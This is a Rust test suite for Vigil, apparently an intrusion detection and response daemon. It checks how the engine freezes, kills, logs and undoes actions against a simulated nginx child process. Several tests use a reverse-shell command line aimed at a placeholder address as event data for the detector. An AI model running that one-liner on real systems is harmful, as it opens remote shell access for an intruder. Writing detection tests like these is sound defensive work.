// SPDX-License-Identifier: Apache-2.0
use std::os::unix::fs::MetadataExt;
use std::path::{Path, PathBuf};
use vigil_core::config::Config;
use vigil_core::engine::{ApiOutcome, Engine};
use vigil_proto::ipc::*;
use vigil_proto::*;

struct Env {
    root: PathBuf,
    service_cg: u64,
}

impl Env {
    fn new(name: &str, vigil_toml: &str, protected_toml: &str) -> Env {
        let root = std::env::temp_dir().join(format!("vigil-eng-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(root.join("etc")).unwrap();
        std::fs::create_dir_all(root.join("cg/system.slice/web.service")).unwrap();
        let service_cg = std::fs::metadata(root.join("cg/system.slice/web.service")).unwrap().ino();
        let base = format!(
            "state_dir = \"{0}/state\"\ncgroup_root = \"{0}/cg\"\nhost = \"test\"\nprofile = \"server\"\ndecision_log_reserve_mb = 0\n{vigil_toml}",
            root.display()
        );
        std::fs::write(root.join("etc/vigil.toml"), base).unwrap();
        std::fs::write(root.join("etc/protected.toml"), protected_toml).unwrap();
        Env { root, service_cg }
    }

    fn etc(&self) -> PathBuf {
        self.root.join("etc")
    }

    fn engine(&self) -> Engine {
        Engine::new(Config::load(&self.etc()).unwrap()).unwrap()
    }
}

impl Drop for Env {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.root);
    }
}

fn k(pid: u32) -> ProcessKey {
    ProcessKey { pid, start_time_ns: u64::from(pid) * 100 }
}

fn ev(p: ProcessKey, cg: u64, kind: EventKind) -> Event {
    Event {
        schema: SCHEMA_VERSION.into(),
        seq: 0,
        boot_ns: 5_000_000_000,
        process: ProcessRef { pid: p.pid, tid: p.pid, start_time_ns: p.start_time_ns, uid: 33, gid: 33, cgroup_id: cg, comm: "x".into() },
        kind,
    }
}

fn image(path: &str) -> Image {
    Image { path: path.into(), path_truncated: false, file: FileKey { dev: 1, ino: 9, generation: 0, ctime_sec: 0, ctime_nsec: 0, subvol: 0 }, flags: FileFlags::default() }
}

/// nginx (service) forks a child that execs a reverse shell.
fn attack(e: &mut Engine, cg: u64) -> Vec<ToResponder> {
    let mut out = Vec::new();
    let snap = |pid, parent, path: &str, cg| ev(k(pid), cg, EventKind::Snapshot(SnapshotEvent { parent: k(parent), image: image(path), argv: vec![path.into()], argv_truncated: false }));
    out.extend(e.on_event(snap(1, 0, "/usr/lib/systemd/systemd", 1), 1));
    out.extend(e.on_event(snap(10, 1, "/usr/sbin/nginx", cg), 2));
    out.extend(e.on_event(ev(k(10), cg, EventKind::Fork(ForkEvent { child: k(11), shares: false })), 3));
    out.extend(e.on_event(
        ev(k(11), cg, EventKind::Exec(ExecEvent {
            filename: "/bin/bash".into(),
            image: image("/usr/bin/bash"),
            interpreter: None,
            argv: vec!["bash".into(), "-c".into(), "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1".into()],
            argv_truncated: false,
            parent: k(10),
            verdict: Verdict::Allowed,
            stdin: Default::default(), stdout: Default::default(),
        })),
        4,
    ));
    out
}

fn executes(cmds: &[ToResponder]) -> Vec<(String, u64, Action)> {
    cmds.iter()
        .filter_map(|c| match c {
            ToResponder::Execute { action_id, decision_seq, action, .. } => Some((action_id.clone(), *decision_seq, action.clone())),
            _ => None,
        })
        .collect()
}

fn decisions(e: &mut Engine) -> Vec<serde_json::Value> {
    let out = e.handle_api(ToCore::Decisions { limit: 100, follow: false }, 0);
    out.replies.into_iter().filter_map(|r| if let FromCore::Decision { record } = r { Some(record) } else { None }).collect()
}

#[test]
fn reverse_shell_in_enforce_emits_freeze_then_kill() {
    let env = Env::new("enforce", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let ex = executes(&attack(&mut e, env.service_cg));
    assert_eq!(ex.len(), 2, "one freeze and one kill, duplicates removed: {ex:?}");
    assert!(matches!(&ex[0].2, Action::FreezeProcess { targets, .. } if targets.contains(&k(11))));
    assert!(matches!(&ex[1].2, Action::KillProcessTree { targets } if targets.contains(&k(11))));
    assert_ne!(ex[0].0, ex[1].0, "action ids are unique");
}

#[test]
fn decision_written_before_command_returned() {
    let env = Env::new("order", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let ex = executes(&attack(&mut e, env.service_cg));
    let recs = decisions(&mut e);
    let d = recs.iter().find(|r| r["seq"] == ex[0].1).expect("decision record for the command");
    assert_eq!(d["kind"], "decision");
    let rules: Vec<&str> = d["signals"].as_array().unwrap().iter().map(|s| s["id"].as_str().unwrap()).collect();
    assert!(rules.contains(&"server_spawns_shell") && rules.contains(&"reverse_shell_args"), "{rules:?}");
    assert_eq!(d["arbiter"]["shadow"], false);
}

#[test]
fn shadow_emits_no_commands_but_logs_would_act() {
    let env = Env::new("shadow", "mode = \"shadow\"\n", "");
    let mut e = env.engine();
    assert!(executes(&attack(&mut e, env.service_cg)).is_empty());
    let recs = decisions(&mut e);
    let d = recs.iter().rev().find(|r| r["kind"] == "decision").expect("decision");
    assert_eq!(d["arbiter"]["shadow"], true);
    assert!(!d["arbiter"]["approved"].as_array().unwrap().is_empty());
    assert!(d["summary"]["en"].as_str().unwrap().contains("would have"), "{}", d["summary"]);
}

#[test]
fn a_protected_program_that_attacks_waits_for_the_owner() {
    // DESIGN 12.4: protection by path covers the program's legitimate state.
    let env = Env::new("protected", "mode = \"enforce\"\n", "paths = [\"/usr/bin/bash\"]\n");
    let mut e = env.engine();
    assert!(executes(&attack(&mut e, env.service_cg)).is_empty(), "never without the owner");
    let recs = decisions(&mut e);
    assert!(recs.iter().any(|r| r["alarm"] == "protected_suspect"), "{recs:?}");
    let h = held(&mut e);
    assert!(!h.is_empty());
    let out = e.handle_api(ToCore::Approve { action_id: None, case: Some(h[0].0) }, 0);
    assert_eq!(executes(&out.commands).len(), h.len(), "{:?}", out.replies);
}

#[test]
fn vigils_own_processes_are_never_offered() {
    let env = Env::new("protected-own", "mode = \"enforce\"\n", "paths = [\"/usr/bin/bash\"]\n");
    let mut e = env.engine();
    e.set_own_pids(vec![11]);
    assert!(executes(&attack(&mut e, env.service_cg)).is_empty());
    assert!(held(&mut e).is_empty());
    let recs = decisions(&mut e);
    let d = recs.iter().rev().find(|r| r["kind"] == "decision").unwrap();
    let checks: Vec<&str> = d["arbiter"]["rejected"].as_array().unwrap().iter().map(|r| r["check"].as_str().unwrap()).collect();
    assert!(!checks.is_empty() && checks.iter().all(|c| *c == "not_protected"), "{checks:?}");
}

#[test]
fn api_requires_root() {
    let env = Env::new("api", "", "");
    let mut e = env.engine();
    let out = e.handle_api(ToCore::Status, 1000);
    assert_eq!(out.replies, vec![FromCore::Error { message: "root required".into() }]);
    assert!(out.commands.is_empty());
    let out = e.handle_api(ToCore::Status, 0);
    assert!(matches!(&out.replies[0], FromCore::Status { status } if status.mode == Mode::Shadow && status.profile == "server"));
}

#[test]
fn panic_off_undoes_all_and_switches_to_shadow() {
    let env = Env::new("panic", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let ex = executes(&attack(&mut e, env.service_cg));
    e.on_responder(FromResponder::Done { action_id: ex[0].0.clone(), undo: Some("u1".into()), error: None });
    e.on_responder(FromResponder::Done { action_id: ex[1].0.clone(), undo: None, error: None });
    let out = e.handle_api(ToCore::PanicOff, 0);
    assert_eq!(out.replies, vec![FromCore::Ok]);
    assert_eq!(out.commands, vec![ToResponder::Undo { action_id: ex[0].0.clone() }], "only reversible actions are undone");
    let st = e.handle_api(ToCore::Status, 0);
    assert!(matches!(&st.replies[0], FromCore::Status { status } if status.mode == Mode::Shadow));
    let recs = decisions(&mut e);
    assert!(recs.iter().any(|r| r["kind"] == "mode_change" && r["to"] == "shadow"));
    assert!(recs.iter().any(|r| r["kind"] == "action_result" && r["action_id"] == ex[0].0));
}

/// The responder has not answered yet: the freeze still comes, so its undo
/// must follow it. (Test 97q on a slow machine: the program stayed frozen.)
#[test]
fn panic_off_and_undo_reach_actions_under_way() {
    for by_case in [false, true] {
        let env = Env::new(&format!("underway{by_case}"), "mode = \"enforce\"\n", "");
        let mut e = env.engine();
        let cmds = attack(&mut e, env.service_cg);
        let mut want = Vec::new();
        let mut case_id = 0;
        for c in &cmds {
            if let ToResponder::Execute { action_id, case, action, .. } = c {
                case_id = *case;
                if !matches!(action, Action::KillProcessTree { .. }) {
                    want.push(action_id.clone());
                }
            }
        }
        assert!(!want.is_empty());
        let req = if by_case { ToCore::Undo { action_id: None, case: Some(case_id) } } else { ToCore::PanicOff };
        let mut got: Vec<String> = e
            .handle_api(req, 0)
            .commands
            .into_iter()
            .map(|c| if let ToResponder::Undo { action_id } = c { action_id } else { panic!("{c:?}") })
            .collect();
        got.sort();
        want.sort();
        assert_eq!(got, want, "a kill cannot be undone, everything else is");
    }
}

#[test]
fn undo_by_case_targets_its_actions() {
    let env = Env::new("undo", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let cmds = attack(&mut e, env.service_cg);
    let case = cmds.iter().find_map(|c| if let ToResponder::Execute { case, .. } = c { Some(*case) } else { None }).unwrap();
    let ex = executes(&cmds);
    e.on_responder(FromResponder::Done { action_id: ex[0].0.clone(), undo: Some("u1".into()), error: None });
    let out = e.handle_api(ToCore::Undo { action_id: None, case: Some(case) }, 0);
    assert_eq!(out.commands, vec![ToResponder::Undo { action_id: ex[0].0.clone() }]);
    let out = e.handle_api(ToCore::Undo { action_id: Some("nope".into()), case: None }, 0);
    assert!(matches!(&out.replies[0], FromCore::Error { .. }));
}

#[test]
fn set_mode_persists_across_restart() {
    let env = Env::new("persist", "mode = \"shadow\"\n", "");
    {
        let mut e = env.engine();
        assert_eq!(e.handle_api(ToCore::SetMode { mode: Mode::Enforce }, 0).replies, vec![FromCore::Ok]);
    }
    let mut e = env.engine();
    assert!(!executes(&attack(&mut e, env.service_cg)).is_empty(), "restarted engine is still in enforce mode");
}

#[test]
fn config_defaults_when_files_missing() {
    let d = std::env::temp_dir().join(format!("vigil-cfg-empty-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    let c = Config::load(&d).unwrap();
    assert_eq!(c.mode, Mode::Shadow);
    assert_eq!(c.ceiling, vigil_arbiter::Level::Remediate);
    assert_eq!(c.profile, vigil_core::module::Profile::Desktop);
    assert_eq!(c.sensor_socket, Path::new("/run/vigil/sensor.sock"));
    assert_eq!(c.responder_socket, Path::new("/run/vigil/responder.sock"));
    assert_eq!(c.api_socket, Path::new("/run/vigil/core.sock"));
    assert_eq!(c.state_dir, Path::new("/var/lib/vigil"));
    assert_eq!(c.record_dir, None);
    assert!(c.protected_paths.is_empty());
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    std::fs::write(d.join("vigil.toml"), "mode = \"loud\"\n").unwrap();
    assert!(Config::load(&d).is_err(), "invalid values are errors, not silent defaults");
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn recording_sink_writes_when_configured() {
    let env = Env::new("record", "", "");
    let rec = env.root.join("rec");
    std::fs::write(env.etc().join("vigil.toml"), format!(
        "state_dir = \"{0}/state\"\ncgroup_root = \"{0}/cg\"\nrecord_dir = \"{1}\"\ndecision_log_reserve_mb = 0\n",
        env.root.display(),
        rec.display()
    ))
    .unwrap();
    let mut e = env.engine();
    attack(&mut e, env.service_cg);
    e.flush().unwrap();
    let files: Vec<_> = std::fs::read_dir(&rec).unwrap().flatten().filter(|f| f.file_name().to_string_lossy().ends_with(".jsonl.zst")).collect();
    assert!(!files.is_empty());
}

#[test]
fn ports_api_lists_listeners_with_class() {
    let env = Env::new("ports", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let snap = |pid: u32, path: &str| ev(k(pid), 1, EventKind::Snapshot(SnapshotEvent { parent: k(1), image: image(path), argv: vec![], argv_truncated: false }));
    e.on_event(snap(10, "/usr/sbin/sshd"), 1);
    e.on_event(snap(11, "/usr/bin/redis-server"), 1);
    let net = |port| NetEvent { family: Family::Inet, addr: "0.0.0.0".parse().unwrap(), port, proto: Proto::Tcp, verdict: Verdict::Allowed, other_net_ns: false , suppressed: 0, rate_limited: false };
    e.on_event(ev(k(10), 1, EventKind::Listener(net(22))), 2);
    e.ports_resync_done(0); // first snapshot: sshd becomes the baseline
    let cmds = e.on_event(ev(k(11), 1, EventKind::Listen(net(6379))), 3);
    assert!(
        cmds.iter().any(|c| matches!(c, ToResponder::Execute { action: Action::BlockPort { port: 6379, .. }, .. })),
        "a public database port is blocked in enforce mode: {cmds:?}"
    );
    let out = e.handle_api(ToCore::Ports, 0);
    let FromCore::Ports { ports } = &out.replies[0] else { panic!("{:?}", out.replies) };
    let class = |p: u16| ports.iter().find(|x| x.port == p).map(|x| x.class.clone());
    assert_eq!(class(22).as_deref(), Some("expected"));
    assert_eq!(class(6379).as_deref(), Some("forbidden"));
}

#[test]
fn a_port_shared_with_an_expected_listener_is_never_blocked() {
    let env = Env::new("sharedport", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let snap = |pid: u32, path: &str| ev(k(pid), 1, EventKind::Snapshot(SnapshotEvent { parent: k(1), image: image(path), argv: vec![], argv_truncated: false }));
    e.on_event(snap(10, "/usr/sbin/nginx"), 1);
    e.on_event(snap(20, "/usr/bin/python3.12"), 1);
    let net = |addr: &str, port| NetEvent { family: if addr.contains(':') { Family::Inet6 } else { Family::Inet }, addr: addr.parse().unwrap(), port, proto: Proto::Tcp, verdict: Verdict::Allowed, other_net_ns: false, suppressed: 0, rate_limited: false };
    e.on_event(ev(k(10), 1, EventKind::Listener(net("0.0.0.0", 8443))), 2);
    e.ports_resync_done(0);
    let cmds = e.on_event(ev(k(20), 1, EventKind::Listen(net("::", 8443))), 3);
    assert!(
        !cmds.iter().any(|c| matches!(c, ToResponder::Execute { action: Action::BlockPort { .. }, .. })),
        "blocking tcp/8443 would cut nginx: {cmds:?}"
    );
}

#[test]
fn undoing_a_block_accepts_the_port() {
    let env = Env::new("acceptport", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    e.on_event(ev(k(11), 1, EventKind::Snapshot(SnapshotEvent { parent: k(1), image: image("/usr/bin/redis-server"), argv: vec![], argv_truncated: false })), 1);
    e.ports_resync_done(0);
    let net = NetEvent { family: Family::Inet, addr: "0.0.0.0".parse().unwrap(), port: 6379, proto: Proto::Tcp, verdict: Verdict::Allowed, other_net_ns: false , suppressed: 0, rate_limited: false };
    let cmds = e.on_event(ev(k(11), 1, EventKind::Listen(net)), 2);
    let id = cmds.iter().find_map(|c| if let ToResponder::Execute { action_id, .. } = c { Some(action_id.clone()) } else { None }).expect("blocked");
    e.on_responder(FromResponder::Done { action_id: id.clone(), undo: Some(id.clone()), error: None });
    e.on_responder(FromResponder::Undone { action_id: id, error: None });
    let out = e.handle_api(ToCore::Ports, 0);
    let FromCore::Ports { ports } = &out.replies[0] else { panic!() };
    assert_eq!(ports.iter().find(|p| p.port == 6379).map(|p| p.class.as_str()), Some("expected"));
}

#[test]
fn secrets_in_argv_never_reach_the_decision_log() {
    let env = Env::new("redact", "mode = \"shadow\"\n", "");
    let mut e = env.engine();
    let snap = |pid, parent, path: &str, cg| ev(k(pid), cg, EventKind::Snapshot(SnapshotEvent { parent: k(parent), image: image(path), argv: vec![path.into()], argv_truncated: false }));
    e.on_event(snap(10, 1, "/usr/sbin/nginx", env.service_cg), 1);
    e.on_event(ev(k(10), env.service_cg, EventKind::Fork(ForkEvent { child: k(11), shares: false })), 2);
    e.on_event(
        ev(k(11), env.service_cg, EventKind::Exec(ExecEvent {
            filename: "/bin/bash".into(),
            image: image("/usr/bin/bash"),
            interpreter: None,
            argv: vec!["bash".into(), "-c".into(), "export DB_PASSWORD=hunter2; bash -i >& /dev/tcp/1.2.3.4/4444 0>&1".into()],
            argv_truncated: false,
            parent: k(10),
            verdict: Verdict::Allowed,
            stdin: Default::default(), stdout: Default::default(),
        })),
        3,
    );
    let log = std::fs::read_dir(env.root.join("state/decisions")).unwrap().flatten().map(|f| std::fs::read_to_string(f.path()).unwrap()).collect::<String>();
    assert!(log.contains("reverse_shell_args"), "the decision is there");
    assert!(!log.contains("hunter2"), "but not the password: {log}");
}

#[test]
fn the_view_socket_serves_reads_only() {
    let env = Env::new("view", "", "");
    let mut e = env.engine();
    for req in [ToCore::Status, ToCore::Cases, ToCore::Ports, ToCore::Decisions { limit: 5, follow: false }] {
        let out = e.handle_view_api(req.clone(), 1000);
        assert!(!matches!(out.replies.first(), Some(FromCore::Error { .. })), "{req:?}: {:?}", out.replies);
    }
    // Verify reads the whole log on core's loop: admin only (review I6).
    for req in [ToCore::PanicOff, ToCore::SetMode { mode: Mode::Enforce }, ToCore::Undo { action_id: None, case: Some(1) }, ToCore::Verify] {
        let out = e.handle_view_api(req.clone(), 0);
        assert_eq!(out.replies, vec![FromCore::Error { message: "read-only socket: use the admin socket (sudo vigil ...)".into() }], "{req:?}");
        assert!(out.commands.is_empty());
    }
    assert_eq!(e.handle_api(ToCore::Status, 0).replies.len(), 1);
}

#[test]
fn view_connections_are_capped() {
    use vigil_core::daemon::Slots;
    let slots = Slots::new(3, 2);
    let a = slots.take(1000).expect("first");
    let _b = slots.take(1000).expect("second");
    assert!(slots.take(1000).is_none(), "one user does not get every slot");
    let c = slots.take(61_200).expect("a slot is left for another user");
    assert!(slots.take(61_300).is_none(), "a fourth viewer waits for a free slot");
    drop(c);
    drop(a);
    assert!(slots.take(1000).is_some(), "a closed connection frees its slot");
}

#[test]
fn decision_log_reserve_is_created_in_the_log_directory() {
    let env = Env::new("reserve", "", "");
    std::fs::write(env.etc().join("vigil.toml"), format!(
        "state_dir = \"{0}/state\"\ncgroup_root = \"{0}/cg\"\ndecision_log_reserve_mb = 1\n",
        env.root.display()
    ))
    .unwrap();
    let _e = env.engine();
    assert_eq!(std::fs::metadata(env.root.join("state/decisions/reserve")).unwrap().len(), 1 << 20);
}

#[test]
fn critical_loss_and_lag_raise_one_alarm_per_window() {
    let env = Env::new("alarm", "", "");
    let mut e = env.engine();
    let s = 1_000_000_000u64;
    e.set_health(10, 0, 50, 1 * s); // bulk losses alone: no alarm
    e.set_health(10, 3, 50, 2 * s); // critical events lost
    e.set_health(10, 5, 50, 3 * s); // more, within 10 min: no second alarm
    e.set_health(10, 5, 2500, 4 * s); // lag above 2 s
    e.set_health(10, 9, 50, 700 * s); // a new window
    let alarms: Vec<(String, String)> = decisions(&mut e)
        .iter()
        .filter(|r| r["kind"] == "alarm")
        .map(|r| (r["alarm"].as_str().unwrap().to_string(), r["detail"].as_str().unwrap().to_string()))
        .collect();
    assert_eq!(
        alarms,
        [
            ("critical_events_lost".into(), "3".into()),
            ("sensor_lag".into(), "2500 ms".into()),
            ("critical_events_lost".into(), "6".into()),
        ]
    );
    let out = e.handle_api(ToCore::Status, 0);
    let Some(FromCore::Status { status }) = out.replies.first() else { panic!("{:?}", out.replies) };
    assert_eq!((status.drops, status.drops_critical, status.lag_ms), (19, 9, 50));
}

#[test]
fn a_watch_cap_hit_raises_an_alarm() {
    let env = Env::new("alarm-watch", "", "");
    let mut e = env.engine();
    e.set_watch_status(10, vec!["/home/u: .mozilla/firefox/*/cookies.sqlite".into()]);
    e.set_watch_status(10, vec!["/home/u: .mozilla/firefox/*/cookies.sqlite".into()]);
    let alarms: Vec<serde_json::Value> = decisions(&mut e).into_iter().filter(|r| r["kind"] == "alarm").collect();
    assert_eq!(alarms.len(), 1, "{alarms:?}");
    assert_eq!(alarms[0]["alarm"], "watch_cap");
    assert!(alarms[0]["summary"]["tr"].as_str().unwrap().contains(".mozilla/firefox"));
}

#[test]
fn core_lag_and_sensor_restarts_count_for_alarms() {
    let env = Env::new("alarm-restart", "", "");
    let mut e = env.engine();
    let s = 1_000_000_000u64;
    // Review I2: core falls behind while the sensor drains promptly.
    e.note_lag(3 * s);
    e.set_health(0, 0, 10, s);
    // Review I3: a restarted sensor counts from zero again.
    e.set_health(0, 7, 10, 2 * s);
    e.set_health(0, 2, 10, 700 * s);
    let alarms: Vec<(String, String)> = decisions(&mut e)
        .iter()
        .filter(|r| r["kind"] == "alarm")
        .map(|r| (r["alarm"].as_str().unwrap().to_string(), r["detail"].as_str().unwrap().to_string()))
        .collect();
    assert_eq!(
        alarms,
        [("sensor_lag".into(), "3000 ms".into()), ("critical_events_lost".into(), "7".into()), ("critical_events_lost".into(), "2".into())]
    );
}

fn snap_ev(pid: u32, parent: u32, path: &str, argv: &[&str], cg: u64) -> Event {
    ev(k(pid), cg, EventKind::Snapshot(SnapshotEvent { parent: k(parent), image: image(path), argv: argv.iter().map(|s| s.to_string()).collect(), argv_truncated: false }))
}

fn rules_of(d: &serde_json::Value) -> Vec<String> {
    d["signals"].as_array().unwrap().iter().map(|s| s["id"].as_str().unwrap().to_string()).collect()
}

#[test]
fn processes_running_at_start_are_judged_once_and_only_reported() {
    let env = Env::new("at-start", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let cg = env.service_cg;
    // A reverse shell below nginx, listed before its parent (lower pid).
    let mut cmds = e.on_event(snap_ev(5, 10, "/usr/bin/bash", &["bash", "-c", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"], cg), 1);
    cmds.extend(e.on_event(snap_ev(1, 0, "/usr/lib/systemd/systemd", &["/sbin/init"], 1), 2));
    cmds.extend(e.on_event(snap_ev(10, 1, "/usr/sbin/nginx", &["nginx"], cg), 3));
    assert!(decisions(&mut e).is_empty(), "judged only when the snapshot is complete");
    // The first live event ends the snapshot.
    cmds.extend(e.on_event(ev(k(10), cg, EventKind::Fork(ForkEvent { child: k(11), shares: false })), 4));
    assert!(executes(&cmds).is_empty(), "notify only: {cmds:?}");
    let recs: Vec<serde_json::Value> = decisions(&mut e).into_iter().filter(|r| r["kind"] == "decision").collect();
    assert_eq!(recs.len(), 1, "{recs:?}");
    let rules = rules_of(&recs[0]);
    assert!(rules.contains(&"server_spawns_shell".to_string()) && rules.contains(&"reverse_shell_args".to_string()), "{rules:?}");
    assert!(recs[0].to_string().contains("running at start"), "{}", recs[0]);
    // Review 1G I3: the summary says so too.
    assert!(recs[0]["summary"]["en"].as_str().unwrap().starts_with("Already running when Vigil started"), "{}", recs[0]["summary"]);
    assert!(recs[0]["summary"]["tr"].as_str().unwrap().starts_with("Vigil başladığında zaten çalışıyordu"), "{}", recs[0]["summary"]);
    // A sensor restart sends the snapshot again: nothing new.
    e.on_event(snap_ev(5, 10, "/usr/bin/bash", &["bash", "-c", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"], cg), 5);
    e.on_event(ev(k(10), cg, EventKind::Fork(ForkEvent { child: k(12), shares: false })), 6);
    assert_eq!(decisions(&mut e).into_iter().filter(|r| r["kind"] == "decision").count(), 1);
}

#[test]
fn an_idle_machine_still_judges_its_snapshot_and_exec_moment_rules_opt_out() {
    let env = Env::new("at-start-idle", "", "");
    let mut e = env.engine();
    let mut img = image("/usr/sbin/sshd");
    img.flags.unlinked = true; // upgraded but not restarted
    e.on_event(ev(k(20), env.service_cg, EventKind::Snapshot(SnapshotEvent { parent: k(1), image: img, argv: vec!["sshd".into()], argv_truncated: false })), 1);
    e.on_event(snap_ev(21, 1, "/tmp/.x/kworker", &["[kworker/0:1]"], 1), 2);
    e.expire(1 + 3_000_000_000);
    let recs: Vec<serde_json::Value> = decisions(&mut e).into_iter().filter(|r| r["kind"] == "decision").collect();
    let rules: Vec<String> = recs.iter().flat_map(rules_of).collect();
    assert!(rules.contains(&"kernel_thread_masquerade".to_string()), "{rules:?}");
    assert!(!rules.contains(&"deleted_binary_exec".to_string()), "{rules:?}");
}

#[test]
fn a_slow_snapshot_is_judged_when_the_sensor_says_it_is_complete() {
    // Review 1G I1: event times are kernel times from the iterator; core may
    // receive them seconds later. The sensor's end marker decides.
    let env = Env::new("at-start-slow", "", "");
    let mut e = env.engine();
    let cg = env.service_cg;
    let s = 1_000_000_000u64;
    e.mark_arrival(10 * s);
    e.on_event(snap_ev(5, 10, "/usr/bin/bash", &["bash", "-c", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"], cg), 1);
    e.expire(11 * s);
    e.mark_arrival(12 * s);
    e.on_event(snap_ev(10, 1, "/usr/sbin/nginx", &["nginx"], cg), 2);
    e.expire(12 * s + s / 2);
    assert!(decisions(&mut e).is_empty(), "nothing judged before the end of the snapshot");
    e.snapshot_done(13 * s);
    let recs: Vec<serde_json::Value> = decisions(&mut e).into_iter().filter(|r| r["kind"] == "decision").collect();
    assert_eq!(recs.len(), 1);
    assert!(rules_of(&recs[0]).contains(&"server_spawns_shell".to_string()), "{:?}", rules_of(&recs[0]));
}

#[test]
fn a_process_judged_live_is_not_judged_again_from_a_snapshot() {
    // Review 1G I2: a sensor restart sends the snapshot again.
    let env = Env::new("at-start-live", "", "");
    let mut e = env.engine();
    attack(&mut e, env.service_cg);
    let before = decisions(&mut e).into_iter().filter(|r| r["kind"] == "decision").count();
    let sh = EventKind::Snapshot(SnapshotEvent { parent: k(10), image: image("/usr/bin/bash"), argv: vec!["bash".into(), "-c".into(), "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1".into()], argv_truncated: false });
    e.on_event(ev(k(11), env.service_cg, sh), 5);
    e.snapshot_done(6);
    assert_eq!(decisions(&mut e).into_iter().filter(|r| r["kind"] == "decision").count(), before);
    // Review m1: the same binary with a new command line (re-exec while the
    // sensor was down) is judged.
    let quiet = EventKind::Snapshot(SnapshotEvent { parent: k(1), image: image("/usr/bin/bash"), argv: vec!["bash".into()], argv_truncated: false });
    e.on_event(ev(k(40), 1, quiet), 7);
    e.snapshot_done(8);
    let n = decisions(&mut e).into_iter().filter(|r| r["kind"] == "decision").count();
    let again = EventKind::Snapshot(SnapshotEvent { parent: k(1), image: image("/usr/bin/bash"), argv: vec!["bash".into(), "-c".into(), "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1".into()], argv_truncated: false });
    e.on_event(ev(k(40), 1, again), 9);
    e.snapshot_done(10);
    assert_eq!(decisions(&mut e).into_iter().filter(|r| r["kind"] == "decision").count(), n + 1);
}

fn nm_snapshot(cg: u64, sandbox: bool) -> Event {
    let mut img = image("/usr/bin/NetworkManager");
    img.flags.other_mnt_ns = true;
    img.flags.sandbox = sandbox;
    ev(k(60), cg, EventKind::Snapshot(SnapshotEvent { parent: k(1), image: img, argv: vec!["NetworkManager".into()], argv_truncated: false }))
}

#[test]
fn systemd_sandboxes_are_trusted_only_inside_system_services() {
    // A test host: NetworkManager (PrivateTmp, ProtectSystem) opens a
    // packet socket for DHCP. A setuid bwrap in a user session can build
    // the same kind of namespace, so a user cgroup earns nothing (review C1).
    let raw = |cg| ev(k(60), cg, EventKind::RawSocket(RawSocketEvent { socket_family: 17, sock_type: 2, protocol: 0 }));
    for (cg_service, sandbox, reported) in [(true, true, false), (true, false, true), (false, true, true)] {
        let env = Env::new(&format!("sandbox-{cg_service}-{sandbox}"), "", "");
        let mut e = env.engine();
        let cg = if cg_service { env.service_cg } else { 1 };
        e.on_event(nm_snapshot(cg, sandbox), 1);
        e.on_event(raw(cg), 2);
        let n = decisions(&mut e).iter().filter(|r| r["kind"] == "decision" && r.to_string().contains("portless_listener")).count();
        assert_eq!(n > 0, reported, "service {cg_service} sandbox {sandbox}");
    }
}

#[test]
fn a_service_started_right_after_a_cgroup_scan_is_still_trusted() {
    // Ubuntu 24.04 VM: the unit's cgroup appeared within 100 ms of the last
    // scan, so the throttled lookup missed it at the exec and again at the
    // packet socket 16 ms later; the DHCP client was reported.
    let env = Env::new("sandbox-fresh-cg", "", "");
    let mut e = env.engine();
    e.on_event(nm_snapshot(999_999, true), 1); // an unknown cgroup: forces a scan now
    std::fs::create_dir_all(env.root.join("cg/system.slice/vt-dhcp.service")).unwrap();
    let cg = std::fs::metadata(env.root.join("cg/system.slice/vt-dhcp.service")).unwrap().ino();
    e.on_event(nm_snapshot(cg, true), 2); // same process moved: re-judged in the new cgroup
    e.on_event(ev(k(60), cg, EventKind::RawSocket(RawSocketEvent { socket_family: 17, sock_type: 2, protocol: 0 })), 3);
    let n = decisions(&mut e).iter().filter(|r| r["kind"] == "decision" && r.to_string().contains("portless_listener")).count();
    assert_eq!(n, 0, "the sandboxed service was reported");
}

/// Soak on Debian 13: since systemd 254 generators run with mounts of their
/// own, still in PID 1's cgroup; every daemon-reload was reported.
#[test]
fn generators_in_systemds_own_cgroup_are_trusted() {
    for (cg, reported) in [("init.scope", 0), ("user.slice", 1)] {
        let env = Env::new(&format!("generator-{cg}"), "", "");
        std::fs::create_dir_all(env.root.join("cg").join(cg)).unwrap();
        let id = std::fs::metadata(env.root.join("cg").join(cg)).unwrap().ino();
        let mut e = env.engine();
        let mut img = image("/usr/libexec/netplan/generate");
        (img.flags.other_mnt_ns, img.flags.sandbox) = (true, true);
        e.on_event(ev(k(60), id, EventKind::Snapshot(SnapshotEvent { parent: k(1), image: img, argv: vec!["generate".into()], argv_truncated: false })), 1);
        let unit = FileAccessEvent { file: FileKey { dev: 1, ino: 5, generation: 0, ctime_sec: 0, ctime_nsec: 0, subvol: 0 }, path: "/run/systemd/system/x.service".into(), class: "system_parts".into(), write: true, op: Default::default(), denied: false };
        e.on_event(ev(k(60), id, EventKind::FileAccess(unit)), 2);
        let n = decisions(&mut e).iter().filter(|r| r["kind"] == "decision" && r.to_string().contains("system_start_changed")).count();
        assert_eq!(n, reported, "{cg}");
    }
}

// ---- Exceptions (TUI 2) -------------------------------------------------

fn raw_by(pid: u32, path: &str, foreign: bool) -> Vec<Event> {
    let mut img = image(path);
    img.flags.other_mnt_ns = foreign;
    vec![
        ev(k(pid), 1, EventKind::Snapshot(SnapshotEvent { parent: k(1), image: img, argv: vec![path.into()], argv_truncated: false })),
        ev(k(pid), 1, EventKind::RawSocket(RawSocketEvent { socket_family: 17, sock_type: 2, protocol: 0 })),
    ]
}

